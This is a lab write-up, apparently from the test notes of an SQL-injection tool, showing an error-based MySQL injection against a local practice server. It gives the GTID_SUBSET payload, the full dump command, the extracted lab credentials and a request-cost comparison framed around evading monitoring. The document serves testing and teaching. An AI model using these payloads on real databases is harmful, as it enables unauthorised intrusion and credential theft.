# LAB-02 — MySQL error-based

**Target** `http://127.0.0.1:8000/mysql/error?id=1`
**Transcript** [`../transcripts/LAB-02-mysql-error-based.txt`](../transcripts/LAB-02-mysql-error-based.txt)

## The sink

Identical injection to LAB-01, with one difference: the handler prints the
exception instead of swallowing it.

```python
except Exception as e:
    return Response(PAGE.format(body=f"<p class=err>Database error: {e}</p>"), ...)
```

```
$ curl -s -G --data-urlencode "id=1'" .../mysql/error
Database error: (1064, "You have an error in your SQL syntax; ... near ''' at line 1")
```

Once the DBMS will print a string of the attacker's choosing, there is no need to
ask one yes/no question per bit — a whole value comes back per request.

## The run

```sh
sqlex -u "http://127.0.0.1:8000/mysql/error?id=1" -t E -b --flush-session \
      --banner --current-user --current-db --dbs -D shop --tables -T users --columns --dump
```

## Result

```
  Technique: error-based
  Title    : MySQL >= 5.6 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (GTID_SUBSET)
  Payload  :  AND GTID_SUBSET(CONCAT_WS(0x28,0x496e6a65637465647e,0x72306f746833783439,0x7e454e44),1337)-- wXyW
```

`GTID_SUBSET` rejects a malformed GTID set by quoting it back, so
`CONCAT_WS('(', 'Injected~', <value>, '~END')` returns the value inside a
recognisable frame. The hex literals avoid quotes entirely.

Same data as LAB-01, same ground truth:

```
[INFO] banner: '8.4.11'
[INFO] current user: 'root@%'
[INFO] current database: 'shop'

+-------------------+----+-------------------+-------+---------------+
| admin@shop.local  | 1  | s3cr3t_adm1n_p4ss | admin | administrator |
| carlos@shop.local | 3  | montoya           | user  | carlos        |
| null@shop.local   | 4  | g0ph3r_r0cks      | user  | nullneun      |
| wiener@shop.local | 2  | peter             | user  | wiener        |
+-------------------+----+-------------------+-------+---------------+
```

## The point of this lab

Cost. Identical target, identical data:

| | requests | wall |
| --- | --- | --- |
| LAB-01, boolean-blind (`-t B`, 8 threads) | 2,485 | 12.2s |
| LAB-02, error-based (`-t E`, 1 thread) | 103 | 1.6s |

A ~24x reduction in requests, single-threaded. On a monitored target that is the
difference between a scan that blends in and one that does not.

## Defects this lab exposed

The extracted values arrived as `8.4.11(` — the post-match cleanup trimmed the
`~` marker but not the `0x28` separator that `CONCAT_WS` puts between fields.
An earlier version of that cleanup stripped *every* `(` and `~` in the value,
which silently corrupted any data containing a parenthesis
([FIXES.md #11](../FIXES.md)).
